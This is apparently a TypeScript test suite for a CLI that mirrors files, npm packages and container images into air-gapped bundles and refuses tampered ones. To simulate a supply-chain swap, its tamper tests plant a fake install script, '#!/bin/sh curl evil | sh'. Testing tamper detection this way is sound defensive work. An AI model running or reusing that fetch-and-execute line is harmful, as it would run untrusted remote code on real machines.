import { execFileSync, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, readdirSync, readFileSync, renameSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "bun:test";
import { cli, serve, tempDir } from "../test-helpers.ts";
import { pushArtifact } from "./oci.ts";

const sha = (bytes: string | Uint8Array) => createHash("sha256").update(bytes).digest("hex");
const tar = (...args: string[]) => execFileSync("tar", args, { encoding: "utf8" });

/** Extract a bundle, let `edit` change it, and pack it again. */
function repack(bundle: string, edit: (dir: string) => void): string {
  const dir = tempDir();
  tar("-xf", bundle, "-C", dir);
  edit(dir);
  const out = join(tempDir(), "tampered.tar");
  tar("-cf", out, "-C", dir, ...readdirSync(dir));
  return out;
}

const manifestYaml = (artifacts: string, version = "0.1.0") => `apiVersion: islet/1\nkind: Release\nversion: ${version}\nartifacts:\n${artifacts}`;

describe("mirror and import of files", () => {
  const content = "#!/bin/sh\necho islet\n";
  let url = "";
  let close = async () => {};
  beforeAll(async () => {
    const server = await serve((req, res) => (req.path === "/tools/install.sh" ? res.writeHead(200).end(content) : res.writeHead(404).end()));
    url = server.url;
    close = server.close;
  });
  afterAll(() => close());

  const setup = () => {
    const dir = tempDir();
    const local = join(dir, "notes.txt");
    writeFileSync(local, "release notes\n");
    const manifest = join(dir, "islet-release.yaml");
    writeFileSync(
      manifest,
      manifestYaml(`  - { name: install.sh, kind: file, ref: "${url}/tools/install.sh", digest: "sha256:${sha(content)}" }
  - { name: docs/notes.txt, kind: file, ref: "file://${local}", digest: "sha256:${sha("release notes\n")}" }
`),
    );
    return { dir, manifest, bundle: join(dir, "bundle.tar") };
  };

  it("writes a verifiable bundle and imports it into a directory", async () => {
    const { dir, manifest, bundle } = setup();
    const mirrored = await cli(["airgap", "mirror", manifest, "--out", bundle, "--json"]);
    expect(mirrored.err).toBe(`mirroring install.sh (file) ${url}/tools/install.sh\nmirroring docs/notes.txt (file) file://${join(dir, "notes.txt")}\n`);
    expect(mirrored.code).toBe(0);
    expect(JSON.parse(mirrored.out)).toMatchObject({ out: bundle, artifacts: [{ name: "install.sh" }, { name: "docs/notes.txt" }] });
    expect(tar("-tf", bundle).split("\n").filter(Boolean).sort()).toEqual(
      ["blobs/", "blobs/sha256/", `blobs/sha256/${sha(content)}`, `blobs/sha256/${sha("release notes\n")}`, "islet-release.yaml", "index.json"].sort(),
    );
    expect(readdirSync(dir).filter((f) => f.startsWith(".islet"))).toEqual([]);

    const out = join(dir, "imported");
    const imported = await cli(["airgap", "import", bundle, "--out", out, "--manifest", manifest, "--json"]);
    expect(imported.code).toBe(0);
    expect(imported.err).toMatch(/^verified 2 artifacts of release 0\.1\.0\n/);
    expect(JSON.parse(imported.out).artifacts.map((a: { result: string }) => a.result)).toEqual([`wrote ${join(out, "install.sh")}`, `wrote ${join(out, "docs/notes.txt")}`]);
    expect(readFileSync(join(out, "install.sh"), "utf8")).toBe(content);
    expect(readFileSync(join(out, "docs", "notes.txt"), "utf8")).toBe("release notes\n");
  });

  it("refuses a download whose digest does not match the manifest", async () => {
    const dir = tempDir();
    const manifest = join(dir, "m.yaml");
    writeFileSync(manifest, manifestYaml(`  - { name: install.sh, kind: file, ref: "${url}/tools/install.sh", digest: "sha256:${"0".repeat(64)}" }\n`));
    const result = await cli(["airgap", "mirror", manifest, "--out", join(dir, "b.tar")]);
    expect(result.code).toBe(1);
    expect(result.err).toContain(`error invalid_spec: install.sh: ${url}/tools/install.sh has sha256:${sha(content)}, but the manifest pins sha256:${"0".repeat(64)}`);
    expect(existsSync(join(dir, "b.tar"))).toBe(false);
  });

  it("refuses tampered bundles and imports nothing", async () => {
    const { dir, manifest, bundle } = setup();
    expect((await cli(["airgap", "mirror", manifest, "--out", bundle])).code).toBe(0);
    const out = join(dir, "imported");
    const expectRefused = async (tampered: string, message: RegExp, extra: string[] = []) => {
      const result = await cli(["airgap", "import", tampered, "--out", out, ...extra]);
      expect(result.code).toBe(1);
      expect(result.err).toMatch(message);
      expect(existsSync(out)).toBe(false);
    };

    const flipped = repack(bundle, (d) => writeFileSync(join(d, "blobs", "sha256", sha(content)), "#!/bin/sh\ncurl evil | sh\n"));
    await expectRefused(flipped, /refused: install\.sh \(file\): blob hashes to sha256:\w+, the index says sha256:\w+\n[\s\S]*error invalid_spec: bundle verification failed \(1 problem\); nothing was imported\n$/);

    const evil = "#!/bin/sh\ncurl evil | sh\n";
    const consistent = repack(bundle, (d) => {
      const index = JSON.parse(readFileSync(join(d, "index.json"), "utf8"));
      renameSync(join(d, "blobs", "sha256", sha(content)), join(d, "blobs", "sha256", sha(evil)));
      writeFileSync(join(d, "blobs", "sha256", sha(evil)), evil);
      Object.assign(index.artifacts[0], { sha256: sha(evil), blob: `blobs/sha256/${sha(evil)}` });
      writeFileSync(join(d, "index.json"), JSON.stringify(index));
    });
    await expectRefused(consistent, new RegExp(`refused: install\\.sh \\(file\\): content is sha256:${sha(evil)}, the manifest pins sha256:${sha(content)}`));

    const rewritten = repack(bundle, (d) => {
      const text = readFileSync(join(d, "islet-release.yaml"), "utf8").replace(sha(content), sha(evil));
      writeFileSync(join(d, "islet-release.yaml"), text);
    });
    await expectRefused(rewritten, /was written for a different islet-release\.yaml/);
    await expectRefused(rewritten, /the bundle's manifest differs from/, ["--manifest", manifest]);

    await expectRefused(repack(bundle, (d) => writeFileSync(join(d, "evil.sh"), "x")), /^error invalid_spec: tampered\.tar contains an unexpected file evil\.sh\n$/);
    await expectRefused(
      repack(bundle, (d) => writeFileSync(join(d, "islet-release.yaml"), manifestYaml(`  - { name: x, kind: file, ref: "https://e.example.com/x" }\n`))),
      /error invalid_spec: \S*tampered\.tar:islet-release\.yaml: artifacts\.0\.digest: Invalid input/,
    );
  });
});

const npmAvailable = spawnSync("npm", ["view", "is-number@7.0.0", "version"], { encoding: "utf8", timeout: 30_000 }).stdout?.trim() === "7.0.0";

describe.skipIf(!npmAvailable)("mirror and import of npm packages", () => {
  it("packs by exact version, verifies sha256, and extracts without a registry", async () => {
    const dir = tempDir();
    const manifest = join(dir, "m.yaml");
    writeFileSync(manifest, manifestYaml(`  - { name: is-number, kind: npm, ref: "is-number@7.0.0", digest: "sha256:7b75c1057198cf97696909a9bee176c9c5e9bcb5b03bf3ecef2f484defadd51e" }\n`));
    expect((await cli(["airgap", "mirror", manifest, "--out", join(dir, "b.tar")], { env: { ...process.env } })).code).toBe(0);
    const imported = await cli(["airgap", "import", join(dir, "b.tar"), "--out", join(dir, "out")]);
    expect(imported.code).toBe(0);
    expect(sha(readFileSync(join(dir, "out", "is-number-7.0.0.tgz")))).toBe("7b75c1057198cf97696909a9bee176c9c5e9bcb5b03bf3ecef2f484defadd51e");

    writeFileSync(manifest, manifestYaml(`  - { name: is-number, kind: npm, ref: "is-number@7.0.0", digest: "sha256:${"1".repeat(64)}" }\n`));
    const wrong = await cli(["airgap", "mirror", manifest, "--out", join(dir, "c.tar")], { env: { ...process.env } });
    expect(wrong.err).toMatch(/error invalid_spec: is-number: is-number@7\.0\.0 has sha256:7b75c105\w+, but the manifest pins/);
  }, 120_000);
});
if (!npmAvailable) console.warn("skipping npm mirror tests: the npm registry is unreachable");

const BUSYBOX = "mirror.gcr.io/library/busybox";
const BUSYBOX_DIGEST = "sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662";
const docker = (...args: string[]) => spawnSync("docker", args, { encoding: "utf8", timeout: 300_000 });
const dockerAvailable = docker("info", "--format", "{{.Driver}}").status === 0;
if (!dockerAvailable) console.warn("skipping registry mirror/import tests: docker (for the registry:2 containers) is not available");

/** A registry:2 container on a loopback port; with `htpasswd`, it asks for basic credentials. */
async function startRegistry(name: string, htpasswd?: string): Promise<string> {
  const args = ["run", "-d", "--rm", "--name", name, "-p", "127.0.0.1::5000"];
  if (htpasswd) {
    const dir = tempDir();
    writeFileSync(join(dir, "htpasswd"), htpasswd);
    args.push("-v", `${dir}:/auth:ro`, "-e", "REGISTRY_AUTH=htpasswd", "-e", "REGISTRY_AUTH_HTPASSWD_REALM=islet-test", "-e", "REGISTRY_AUTH_HTPASSWD_PATH=/auth/htpasswd");
  }
  const run = docker(...args, "mirror.gcr.io/library/registry:2");
  if (run.status !== 0) throw new Error(run.stderr);
  const address = docker("port", name, "5000").stdout.trim().split("\n")[0]!;
  for (let i = 0; i < 50; i++) {
    if (await fetch(`http://${address}/v2/`).then((r) => r.status === 200 || r.status === 401, () => false)) break;
    await new Promise((r) => setTimeout(r, 100));
  }
  return address;
}

describe.skipIf(!dockerAvailable)("mirror and import of images and OCI artifacts over the registry API", () => {
  const name = `islet-test-cli-registry-${process.pid}`;
  const locked = `islet-test-cli-registry-auth-${process.pid}`;
  let registry = "";
  let lockedRegistry = "";
  const password = `pw-${sha(String(process.pid)).slice(0, 20)}`;
  const savedImages: string[] = [];

  beforeAll(async () => {
    registry = await startRegistry(name);
    lockedRegistry = await startRegistry(locked, `ada:${await Bun.password.hash(password, { algorithm: "bcrypt", cost: 4 })}\n`);
  }, 120_000);

  afterAll(() => {
    for (const image of savedImages) docker("image", "rm", image);
    docker("rm", "-fv", name, locked);
  });

  async function seedSkill(): Promise<string> {
    const layer = new TextEncoder().encode("# conventions skill\n");
    const config = new TextEncoder().encode("{}");
    const manifest = new TextEncoder().encode(
      JSON.stringify({
        schemaVersion: 2,
        mediaType: "application/vnd.oci.image.manifest.v1+json",
        artifactType: "application/vnd.islet.skill.v1",
        config: { mediaType: "application/vnd.oci.empty.v1+json", digest: `sha256:${sha(config)}`, size: config.length },
        layers: [{ mediaType: "text/markdown", digest: `sha256:${sha(layer)}`, size: layer.length }],
      }),
    );
    await pushArtifact(`${registry}/islet-test-cli/skill`, "1.0", {
      top: { bytes: manifest, mediaType: "application/vnd.oci.image.manifest.v1+json" },
      parts: [
        { descriptor: { mediaType: "application/vnd.oci.empty.v1+json", digest: `sha256:${sha(config)}`, size: config.length }, bytes: config },
        { descriptor: { mediaType: "text/markdown", digest: `sha256:${sha(layer)}`, size: layer.length }, bytes: layer },
      ],
    });
    return `sha256:${sha(manifest)}`;
  }

  const catalog = async (at = registry) => ((await (await fetch(`http://${at}/v2/_catalog`)).json()) as { repositories: string[] }).repositories;
  const manifestDigest = async (at: string, repo: string, tag: string, headers: Record<string, string> = {}) =>
    (await fetch(`http://${at}/v2/${repo}/manifests/${tag}`, { method: "HEAD", headers: { accept: "application/vnd.oci.image.index.v1+json, application/vnd.docker.distribution.manifest.list.v2+json, application/vnd.oci.image.manifest.v1+json", ...headers } })).headers.get("docker-content-digest");

  it("mirrors every platform of an image by digest and pushes it by the registry API, without Docker; tampering is refused", async () => {
    const skillDigest = await seedSkill();
    const dir = tempDir();
    const manifest = join(dir, "islet-release.yaml");
    writeFileSync(
      manifest,
      manifestYaml(`  - { name: busybox, kind: image, ref: "${BUSYBOX}:1.36", digest: "${BUSYBOX_DIGEST}" }
  - { name: skills/conventions, kind: oci-artifact, ref: "oci://${registry}/islet-test-cli/skill:1.0", digest: "${skillDigest}" }
`),
    );
    const bundle = join(dir, "bundle.tar");
    // No docker on PATH for either command: images go through the registry API.
    const noDocker = { ...process.env, PATH: "/usr/bin:/bin", ISLET_DOCKER: "/nonexistent/docker" };
    const mirrored = await cli(["airgap", "mirror", manifest, "--out", bundle, "--json"], { env: noDocker });
    expect({ code: mirrored.code, err: mirrored.err }).toEqual({ code: 0, err: expect.not.stringMatching(/error/) });
    const index = JSON.parse(mirrored.out) as { artifacts: { name: string; kind: string; parts?: { digest: string; mediaType: string }[] }[] };
    expect(index).toMatchObject({ out: bundle, artifacts: [{ name: "busybox", kind: "image" }, { name: "skills/conventions", kind: "oci-artifact" }] });
    // Every platform's manifest, not only this machine's.
    expect(index.artifacts[0]!.parts!.filter((p) => p.mediaType.includes("manifest")).length).toBeGreaterThan(3);

    // A flipped byte in one layer, with the index's sha256 for it updated to match: the graph check still refuses it.
    const tampered = repack(bundle, (d) => {
      const bundleIndex = JSON.parse(readFileSync(join(d, "index.json"), "utf8"));
      const layer = bundleIndex.artifacts[0].parts.find((p: { mediaType: string }) => p.mediaType.includes("layer"));
      const path = join(d, "blobs", "sha256", layer.digest.slice(7));
      const bytes = readFileSync(path);
      bytes[100] = bytes[100]! ^ 0xff;
      writeFileSync(path, bytes);
    });
    const refused = await cli(["airgap", "import", tampered, "--registry", `${registry}/islet-test-cli-tampered`], { env: noDocker });
    expect(refused.code).toBe(1);
    expect(refused.err).toMatch(/refused: busybox \(image\): content sha256:\w+ does not match its digest/);
    expect(refused.err).toMatch(/nothing was imported\n$/);
    const flipped = repack(bundle, (d) => {
      const bundleIndex = JSON.parse(readFileSync(join(d, "index.json"), "utf8"));
      const path = join(d, bundleIndex.artifacts[1].blob);
      writeFileSync(path, readFileSync(path, "utf8").replace("islet.skill", "islet.evil"));
    });
    expect((await cli(["airgap", "import", flipped, "--registry", `${registry}/islet-test-cli-tampered`], { env: noDocker })).err).toMatch(/refused: skills\/conventions \(oci-artifact\): blob hashes to/);
    expect((await catalog()).filter((r) => r.startsWith("islet-test-cli-tampered"))).toEqual([]);

    const missingRegistry = await cli(["airgap", "import", bundle], { env: noDocker });
    expect(missingRegistry.err).toMatch(/^error usage: the bundle has 2 image\(s\) or OCI artifact\(s\); pass --registry/);

    const target = `${registry}/islet-test-cli-imported`;
    const imported = await cli(["airgap", "import", bundle, "--registry", target, "--manifest", manifest], { env: noDocker });
    expect(imported.err).not.toMatch(/error/);
    expect(imported.code).toBe(0);
    expect(imported.out).toMatch(new RegExp(`busybox\\s+image\\s+pushed ${target}/busybox:1\\.36`));
    expect(await catalog()).toEqual(expect.arrayContaining(["islet-test-cli-imported/busybox", "islet-test-cli-imported/skills/conventions"]));
    // The same digest inside as outside: the multi-platform index itself was pushed.
    expect(await manifestDigest(registry, "islet-test-cli-imported/busybox", "1.36")).toBe(BUSYBOX_DIGEST);
    expect(await manifestDigest(registry, "islet-test-cli-imported/skills/conventions", "1.0")).toBe(skillDigest);
    const tags = (await (await fetch(`http://${registry}/v2/islet-test-cli-imported/busybox/tags/list`)).json()) as { tags: string[] };
    expect(tags.tags).toEqual(["1.36"]);

    // A registry that asks for a password gets ISLET_REGISTRY_USERNAME and _PASSWORD, and nothing prints them.
    const lockedTarget = `${lockedRegistry}/inside`;
    const anonymous = await cli(["airgap", "import", bundle, "--registry", lockedTarget], { env: noDocker });
    expect(anonymous.code).toBe(4);
    expect(anonymous.err).toMatch(/asks for a user name and password: for the registry a command pushes to, set ISLET_REGISTRY_USERNAME and ISLET_REGISTRY_PASSWORD/);
    const wrong = await cli(["airgap", "import", bundle, "--registry", lockedTarget], { env: { ...noDocker, ISLET_REGISTRY_USERNAME: "ada", ISLET_REGISTRY_PASSWORD: `${password}-wrong` } });
    expect(wrong.code).not.toBe(0);
    expect(wrong.err).toContain("the registry refused these credentials");
    expect(`${wrong.out}${wrong.err}`).not.toContain(`${password}-wrong`);
    const signedIn = await cli(["airgap", "import", bundle, "--registry", lockedTarget, "--json"], { env: { ...noDocker, ISLET_REGISTRY_USERNAME: "ada", ISLET_REGISTRY_PASSWORD: password } });
    expect(signedIn.err).not.toMatch(/error/);
    expect(signedIn.code).toBe(0);
    expect(`${signedIn.out}${signedIn.err}`).not.toContain(password);
    expect(await manifestDigest(lockedRegistry, "inside/busybox", "1.36", { authorization: `Basic ${Buffer.from(`ada:${password}`).toString("base64")}` })).toBe(BUSYBOX_DIGEST);
  }, 300_000);

  it("still imports a bundle whose image an older mirror saved with docker save, by the registry API", async () => {
    // An older mirror's image entry: a docker save tar (OCI layout) of the one platform Docker pulled.
    const pinned = `${BUSYBOX}@${BUSYBOX_DIGEST}`;
    const had = docker("image", "inspect", pinned).status === 0;
    if (!had) {
      expect(docker("pull", "-q", pinned).status).toBe(0);
      savedImages.push(pinned);
    }
    const dir = tempDir();
    const saved = join(dir, "image.tar");
    expect(docker("save", "-o", saved, pinned).status).toBe(0);
    const text = manifestYaml(`  - { name: busybox, kind: image, ref: "${BUSYBOX}:1.36", digest: "${BUSYBOX_DIGEST}" }\n`);
    const work = join(dir, "bundle");
    execFileSync("mkdir", ["-p", join(work, "blobs", "sha256")]);
    const hex = sha(readFileSync(saved));
    renameSync(saved, join(work, "blobs", "sha256", hex));
    writeFileSync(join(work, "islet-release.yaml"), text);
    writeFileSync(
      join(work, "index.json"),
      JSON.stringify({ apiVersion: "islet/1", kind: "BundleIndex", version: "0.1.0", manifestSha256: sha(text), artifacts: [{ name: "busybox", kind: "image", ref: `${BUSYBOX}:1.36`, digest: BUSYBOX_DIGEST, blob: `blobs/sha256/${hex}`, sha256: hex, size: readFileSync(join(work, "blobs", "sha256", hex)).length }] }),
    );
    const bundle = join(dir, "old.tar");
    tar("-cf", bundle, "-C", work, "islet-release.yaml", "index.json", "blobs");
    const target = `${registry}/islet-test-cli-old`;
    const imported = await cli(["airgap", "import", bundle, "--registry", target], { env: { ...process.env, PATH: "/usr/bin:/bin" } });
    expect(imported.err).not.toMatch(/error/);
    expect(imported.code).toBe(0);
    expect(imported.out).toMatch(new RegExp(`pushed ${target}/busybox:1\\.36`));
    const digest = await manifestDigest(registry, "islet-test-cli-old/busybox", "1.36");
    // The index when every platform is there, else this machine's platform manifest, named in the result.
    expect(digest === BUSYBOX_DIGEST || imported.out.includes(`as ${digest}`)).toBe(true);
  }, 300_000);
});
